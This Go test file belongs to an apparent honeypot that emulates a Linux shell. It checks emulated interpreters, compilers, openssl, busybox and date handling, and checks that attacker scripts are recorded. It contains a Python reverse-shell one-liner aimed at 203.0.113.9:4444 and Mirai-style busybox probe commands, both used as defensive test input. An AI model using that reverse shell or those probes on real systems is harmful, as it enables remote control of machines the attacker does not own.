package core

import (
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/shell"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
)

func TestPython(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	m := d.Machine
	for _, c := range [][2]string{
		{`print("hi", 1+2*3, "a"*3)`, "hi 7 aaa\n"},
		{`import torch; print(torch.cuda.is_available(), torch.cuda.device_count())`, "True 8\n"},
		{`import torch;print(torch.cuda.get_device_name(0))`, m.GPUName + "\n"},
		{`import os; os.system("echo $((6*7))")`, "42\n"},
		{`import os; print(os.popen("whoami").read().strip())`, "root\n"},
		{`import subprocess as s; print(s.check_output(["id", "-u"]).decode())`, "0\n\n"},
		{`import socket,platform; print(socket.gethostname(), platform.system())`, m.Hostname + " Linux\n"},
		{`import sys; print(sys.version_info[0]); sys.exit(0); print("no")`, "3\n"},
		{`exec(__import__('base64').b64decode('cHJpbnQoIm9rIik='))`, "ok\n"},
		{`x = "abc"; print(x[::-1], x[1:], x[-1], len(x), x.upper())`, "cba bc c 3 ABC\n"},
		{"import os\nfor i in range(3):\n    print(i)", "0\n1\n2\n"},
		{`print([1, "a", None, 1.5, True])`, "[1, 'a', None, 1.5, True]\n"},
		{`print(10/4, 7//2, -7%3, 2**10)`, "2.5 3 2 1024\n"},
	} {
		if out, errs, _ := testkit.RunWith(d, "root", "python3", "", "-c", c[0]); out != c[1] || errs != "" {
			t.Errorf("%s\n got %q %q\nwant %q", c[0], out, errs, c[1])
		}
	}
	complain(t, []complaint{
		{"python3", "", a("-c", "print(1/0)"), "Traceback (most recent call last):\n  File \"<string>\", line 1, in <module>\nZeroDivisionError: division by zero\n", 1},
		{"python3", "", a("-c", "\nimport nope"), "Traceback (most recent call last):\n  File \"<string>\", line 2, in <module>\nModuleNotFoundError: No module named 'nope'\n", 1},
		{"python3", "", a("-c", "print(x)"), "Traceback (most recent call last):\n  File \"<string>\", line 1, in <module>\nNameError: name 'x' is not defined\n", 1},
		{"python3", "", a("x.py"), "python3: can't open file '/root/x.py': [Errno 2] No such file or directory\n", 2},
		{"python3", "", a("-m", "nope"), "/usr/bin/python3: No module named nope\n", 1},
	})
	check(t, []cmdTest{
		{"python3", "", a("--version"), "Python 3.12.3\n"},
		{"python3", "print('from stdin')", nil, "from stdin\n"},
		{"python3", `{"a": [1, 2]}`, a("-m", "json.tool"), "{\n    \"a\": [\n        1,\n        2\n    ]\n}\n"},
	})
}

func TestScriptsAreRecorded(t *testing.T) {
	b := newBox(t)
	const shellcode = `import socket,os,pty;s=socket.socket();s.connect(("203.0.113.9",4444));pty.spawn("/bin/sh")`
	b.want(`cd /tmp; echo 'print("x")' > a.py; python3 a.py; perl -e 'print "a"x3 . "\n"; system("echo b")'; perl -e 'use Socket; $i="203.0.113.9"; print "no"'; php -r 'echo "p\n";'; node -e 'console.log("n")'; ruby -e 'puts "r"'; echo a1 | perl -pe 's/\d/N/'`,
		"x\naaa\nb\nnop\nn\nr\naN\n")
	start := time.Now()
	out, _ := b.as("root", "timeout 1 python3 -c '"+shellcode+"'; echo $?")
	if !strings.HasSuffix(out, "124\n") || time.Since(start) > raced.Limit(5*time.Second) {
		t.Errorf("a reverse shell gave %q", out)
	}
	found := map[string]bool{}
	for _, e := range b.events(ScriptRun) {
		found[e.Data["interpreter"].(string)] = true
		if e.Command == shellcode && e.Data["target"] != "203.0.113.9:4444" {
			t.Errorf("target %v", e.Data["target"])
		}
	}
	for _, l := range []string{"python", "perl", "php", "node", "ruby"} {
		if !found[l] {
			t.Errorf("no %s was recorded", l)
		}
	}
	if e := b.events(event.Forward); len(e) != 1 || e[0].Data["target"] != "203.0.113.9:4444" {
		t.Errorf("connections: %+v", e)
	}
}

func TestCompiling(t *testing.T) {
	b := newBox(t)
	b.want(`cd /tmp; echo 'int main(void){return 0;}' > a.c; gcc -O2 -o a a.c && file -b a | cut -d, -f1; ls -l a | cut -c1-10; gcc -c a.c; file -b a.o | cut -d, -f1; gcc; gcc no.c; echo 'int f;' > f.c; gcc f.c 2>&1 | tail -1; gcc -dumpversion; gcc --version | head -1; ./a; echo $?`,
		"ELF 64-bit LSB pie executable\n-rwxr-xr-x\nELF 64-bit LSB relocatable\ngcc: fatal error: no input files\ncompilation terminated.\ncc1: fatal error: no.c: No such file or directory\ncompilation terminated.\n"+
			"collect2: error: ld returned 1 exit status\n13\ngcc (Ubuntu 13.3.0-6ubuntu2~24.04.1) 13.3.0\n0\n")
	b.want(`cd /tmp; mkdir m; cd m; make; make x; printf 'OBJ = a.o b.o\nCFLAGS := -O2\nall: prog\nprog: $(OBJ)\n\t@echo linking\n\ttouch $@\n%%.o: %%.c\n\ttouch $@ # $<\nclean:\n\trm -f prog $(OBJ)\n' > Makefile; touch a.c b.c; make; make; make prog; make clean; make -s; make nope`,
		"make: *** No targets specified and no makefile found.  Stop.\nmake: *** No rule to make target 'x'.  Stop.\ntouch a.o # a.c\ntouch b.o # b.c\nlinking\ntouch prog\nmake: Nothing to be done for 'all'.\n"+
			"make: 'prog' is up to date.\nrm -f prog a.o b.o\nlinking\nmake: *** No rule to make target 'nope'.  Stop.\n")
	kept := false
	for _, e := range b.events(ScriptRun) {
		kept = kept || e.Data["interpreter"] == "gcc" && strings.Contains(e.Command, "int main") && e.SHA256 != ""
	}
	if !kept {
		t.Error("source code was not kept")
	}
}

func TestOpenssl(t *testing.T) {
	check(t, []cmdTest{
		{"openssl", "", a("passwd", "-1", "-salt", "abcdefgh", "password"), "$1$abcdefgh$G//4keteveJp0qb8z2DxG/\n"},
		{"openssl", "", a("passwd", "-apr1", "-salt", "abcdefgh", "password"), "$apr1$abcdefgh$FBwExRW4dCc8aL.OvjpIE1\n"},
		{"openssl", "hello\n", a("enc", "-base64"), "aGVsbG8K\n"},
		{"openssl", "aGVsbG8K\n", a("base64", "-d"), "hello\n"},
		{"openssl", "aGVsbG8K", a("enc", "-base64", "-d", "-A"), "hello\n"},
		{"openssl", "a", a("md5"), "MD5(stdin)= 0cc175b9c0f1b6a831c399e269772661\n"},
		{"openssl", "", a("version"), "OpenSSL 3.0.13 30 Jan 2024 (Library: OpenSSL 3.0.13 30 Jan 2024)\n"},
	})
	out, _, _ := testkit.Run("openssl", "", "passwd", "-6", "x")
	if len(out) != 3+16+1+86+1 || !strings.HasPrefix(out, "$6$") {
		t.Errorf("-6 gives %q", out)
	}
	if out, _, _ = testkit.Run("openssl", "", "rand", "-hex", "100"); len(out) != 201 {
		t.Errorf("rand gives %q", out)
	}
}

// Without a terminal, the password is a line of standard input.
func TestOpensslReadsPassword(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	b.want(`cd /tmp; echo hello | openssl enc -aes-256-cbc -pbkdf2 -pass pass:one -out e; echo one | openssl enc -d -aes-256-cbc -pbkdf2 -in e`, "enter AES-256-CBC decryption password:\nhello\n")
	b.want(`cd /tmp; printf 'two\ntwo\nbody' | openssl enc -aes-256-cbc -pbkdf2 -out f 2>&1; openssl enc -d -aes-256-cbc -pbkdf2 -in f -k two; echo; openssl enc -d -aes-256-cbc -pbkdf2 -in f </dev/null 2>&1 | head -2`,
		"enter AES-256-CBC encryption password:\nVerifying - enter AES-256-CBC encryption password:\nbody\nenter AES-256-CBC decryption password:\nbad password read\n")
	for in, want := range map[string]string{
		`two\n`:        "\nVerifying - enter AES-256-CBC encryption password:\nbad password read\n",
		`two\nthree\n`: "\nVerifying - enter AES-256-CBC encryption password:\nVerify failure\nbad password read\n",
		`two`:          "\nbad password read\n",
		`\n\n`:         "\nVerifying - enter AES-256-CBC encryption password:\n",
	} {
		b.want(`printf '`+in+`' | openssl enc -aes-256-cbc -pbkdf2 -in /etc/hostname -out /tmp/g 2>&1 | grep -v :UI_process:`, "enter AES-256-CBC encryption password:"+want)
	}
}

// These are what the Mirai family and its relations send, and what they look for in the answer.
func TestBusybox(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	b.want(`/bin/busybox RRVHZ; echo $?; busybox MIRAI 2>/dev/null; cd /dev/shm; cat .s || cp /bin/echo .s; /bin/busybox cat .none; /bin/busybox echo -e '\x44\x49\x52'; ./.s hi; busybox ls -d none; busybox rm none; busybox mkdir /etc; busybox head none; busybox cp none x`,
		"RRVHZ: applet not found\n127\ncat: .s: No such file or directory\ncat: can't open '.none': No such file or directory\nDIR\nhi\nls: none: No such file or directory\nrm: can't remove 'none': No such file or directory\n"+
			"mkdir: can't create directory '/etc': File exists\nhead: none: No such file or directory\ncp: can't stat 'none': No such file or directory\n")
	b.want(`/bin/busybox cat /proc/self/exe | head -c 5000 | cmp - /bin/busybox -n 3072 && echo same; busybox dd if=/proc/self/exe bs=22 count=1 2>/dev/null | xxd -p; busybox sh -c 'echo $0 in'; busybox --list | grep -c '^cat$'`,
		"same\n7f454c4602010100000000000000000003003e000100\nsh in\n1\n")
	out, st := b.as("root", "busybox")
	if st != 0 || !strings.HasPrefix(out, "BusyBox v1.36.1 (Ubuntu 1:1.36.1-6ubuntu3.1) multi-call binary.\n") || !strings.Contains(out, "Currently defined functions:\n\t[, ") {
		t.Errorf("usage %d %q", st, out)
	}
	for _, name := range strings.Fields(applets) { // each one listed has to answer
		if out, _, _ := testkit.RunWith(b.d, "root", "busybox", "", name, "--help"); strings.Contains(out, "applet not found") {
			t.Errorf("%s is listed but missing", name)
		}
	}
}

func TestDates(t *testing.T) {
	at := func(s string) string { // the tests' clock says Thursday 24 December 2026, 03:04:05
		v, ok := parseDate(s, testkit.Now)
		if !ok {
			return "bad"
		}
		return v.UTC().Format("2006-01-02 15:04:05")
	}
	for in, want := range map[string]string{
		"now": "2026-12-24 03:04:05", "yesterday": "2026-12-23 03:04:05", "2 days ago": "2026-12-22 03:04:05", "+1 hour": "2026-12-24 04:04:05", "1 month": "2027-01-24 03:04:05",
		"next week": "2026-12-31 03:04:05", "last year": "2025-12-24 03:04:05", "@0": "1970-01-01 00:00:00", "2026-01-02": "2026-01-02 00:00:00", "2026-01-02 03:04": "2026-01-02 03:04:00",
		"2026-01-02T03:04:05Z": "2026-01-02 03:04:05", "2026-01-02T03:04:05+08:00": "2026-01-01 19:04:05", "Jan 5 2020": "2020-01-05 00:00:00", "5 Jan 2020 7pm": "2020-01-05 19:00:00",
		"friday": "2026-12-25 00:00:00", "last monday": "2026-12-21 00:00:00", "tomorrow 10:30": "2026-12-25 10:30:00", "20260102": "2026-01-02 00:00:00", "3 weeks ago 12:00": "2026-12-03 12:00:00",
		"junk": "bad", "25:00": "bad", "32 Jan": "bad", "@99999999999999999999": "bad",
	} {
		if got := at(in); got != want {
			t.Errorf("%q is %s, want %s", in, got, want)
		}
	}
	check(t, []cmdTest{
		{"date", "", nil, "Thu Dec 24 03:04:05 UTC 2026\n"},
		{"date", "", a("+%s %F %T %j %u %U %y %e %I %p"), "1798081445 2026-12-24 03:04:05 358 4 51 26 24 03 AM\n"},
		{"date", "", a("-R"), "Thu, 24 Dec 2026 03:04:05 +0000\n"},
		{"date", "", a("-Iseconds"), "2026-12-24T03:04:05+00:00\n"},
		{"date", "", a("--rfc-3339=ns"), "2026-12-24 03:04:05.000000000+00:00\n"},
		{"date", "", a("-d", "2026-02-03", "+%-d/%-m %_H %^b %3N"), "3/2  0 FEB 000\n"},
	})
	complain(t, []complaint{{"date", "", a("-d", "junk"), "date: invalid date ‘junk’\n", 1}, {"date", "", a("junk"), "date: invalid date ‘junk’\n", 1}})
}

func TestFindingCommands(t *testing.T) {
	b := newBox(t)
	defer b.stop()
	b.want(`which cat nope; echo $?; which; echo $?; which -a cat; whereis cat | cut -d' ' -f1,2; echo x | nohup cat; timeout 0.1 sleep 9; echo $?; timeout 9 nosuch; env -i B=2 env; env A=1 sh -c 'echo $A'; nice -n 5 echo n; yes x | head -2; printenv NOPE; echo $?`,
		"/usr/bin/cat\n1\n1\n/usr/bin/cat\n/bin/cat\ncat: /usr/bin/cat\nx\n124\ntimeout: failed to run command ‘nosuch’: No such file or directory\nB=2\n1\nn\nx\nx\n1\n")
}

// Every command has to put up with no arguments, odd arguments and odd input, and come back.
func TestEveryCommandComesBack(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	long := strings.Repeat("A", 70_000)
	for _, name := range shell.Names() {
		e, _ := shell.Lookup(name)
		if e.Path == "" {
			continue
		}
		for _, args := range [][]string{nil, {"--help"}, {"--version"}, {"-"}, {"\xff\xfe"}, {"-\x00"}, {"-n", "99999999999999999999"}, {long[:5000]}, {"-c", "-1", "/etc/passwd"}, {"/", "/"}} {
			start := time.Now()
			testkit.RunWith(d, "root", name, long+"\x00\xff\n\n", args...)
			if took := time.Since(start); took > raced.Limit(6*time.Second) {
				t.Errorf("%s %.40q took %s", name, args, took)
			}
		}
	}
}

func FuzzPHP(f *testing.F) {
	f.Add(`echo "a\n"; system("echo b");`)
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	f.Fuzz(func(_ *testing.T, src string) {
		if !strings.Contains(src, "sleep") && !strings.Contains(src, "connect") {
			testkit.RunWith(d, "root", "php", "", "-r", src)
		}
	})
}

func FuzzMake(f *testing.F) {
	f.Add("A=$(B)\nB=$(A)\nall: a b\n\techo $@ $< $(A)\n%: %.c\n\t@-false\n")
	f.Add("a: b\nb: a\n\techo")
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	f.Fuzz(func(_ *testing.T, src string) {
		testkit.RunWith(d, "root", "make", src, "-n", "-f", "-")
	})
}

// TestScriptsFromAPipeWithAName: an installer is often run as bash <(curl …), and python3 <(…).
func TestScriptsFromAPipeWithAName(t *testing.T) {
	b := newBox(t)
	for _, sh := range []string{"bash", "sh", "bash -x -u", "dash"} {
		want := "hi 1\n"
		if strings.Contains(sh, "-x") {
			want = "+ echo 'hi 1'\n" + want
		}
		b.want(sh+` <(echo 'echo "hi $1"') 1`, want)
	}
	b.want(`python3 <(echo 'import sys; print("hi", sys.argv[1])') 1`, "hi 1\n")
	b.want(`python3 -c 'import sys; print(open(sys.argv[1]).read())' <(echo hi)`, "hi\n\n")
	b.want(`perl <(echo 'print "hi $ARGV[0]\n"') 1`, "hi 1\n")
	b.want(`bash /dev/fd/9 9<<<'echo $0 $#' a b; bash /proc/self/fd/9 9<<<'echo $0'`, "/dev/fd/9 2\n/proc/self/fd/9\n")
	b.want(`bash /dev/fd/77; echo $?`, "bash: /dev/fd/77: No such file or directory\n127\n")
	n := 0
	for _, e := range b.events(shell.ScriptRun) {
		if e.File == "/dev/fd/63" && e.SHA256 != "" {
			n++
		}
	}
	if n != 4 {
		t.Errorf("%d scripts were kept", n)
	}
}
